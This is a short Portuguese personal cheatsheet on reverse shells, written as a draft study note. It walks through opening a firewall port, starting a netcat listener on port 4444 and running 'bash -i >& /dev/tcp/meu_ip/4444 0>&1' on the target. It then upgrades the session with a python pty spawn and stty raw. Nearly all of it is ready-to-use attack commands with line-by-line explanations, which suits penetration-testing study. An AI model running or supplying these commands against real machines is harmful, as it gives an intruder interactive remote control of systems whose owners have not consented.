---
tipo: cheatsheet
categoria:
ferramenta_tecnologia:
tags:
  - cheatsheet
criado:
  "{ date }":
atualizado:
  "{ date }":
status: rascunho
---

# Reverse shell

## Conceito

```
- Minha maquina escuta na 4444 e envia comandos
- Alvo, inicia a conxão de saida para minha porta 4444
```

## Alvo te vê ?

1. Sua maquina `ip -br a` pegue seu ip, e o ip do seu alvo
2. Teste se alvo alcança seu ip `ping seu_ip`

## Libere sua porta

``` regras
sudo ufw allow from ip_alvo to any port 4444 proto tcp
sudo ufw reload
```

``` conferir
sudo ufw status numbered
```

## Subir listener

Sua maquian suba a escuta 

```
sudo nc -lvnp 4444
-l listener (modo escuta)
-v vebose (Exibe informações adicionais)
-n sem DNS (não faz resolução dns)
-p porta (pede numero da porta)
```

Caso porta esteja em uso:

``` Analise_quem_usa
sudo ss -tulnp | grep 4444
```

troque de porta ou da um signal 9 nela

## Alvo dispara o reverse shell 

``` digite_no_alvo
bash -c 'bash -i >& /dev/tcp/meu_ip/4444 0>&1'
-c                     informa que proximo argumento tem um comando
bash -i                inicia um shell interativo
>&                     redirecionamos (stdout) e (stderr) para destino
/dev/tcp/meu_ip/4444   bash interpreta como tentativa fazer conexão
0>&1                   entrada padrão (0) utiliza mesmo destino da saida padrão
```

## Melhorar o shell

no seu terminal, o seu shell
para que ele possa usar setas ctrl+c etc

``` melhorando_shell
1. python3 -c 'import pty; pty.spawn("/bin/bash")'     pseudoterminal emulado
   aperte enter duas vezes
   [Enter][Enter]
   
2. Ctrl + z   utilizamos signal 19 stop para suspender o devolvendo controle ao shell pai
3. stty raw -echo; fg     coloca terminal pra funcionar akkakka
4. export TERM=xterm
```

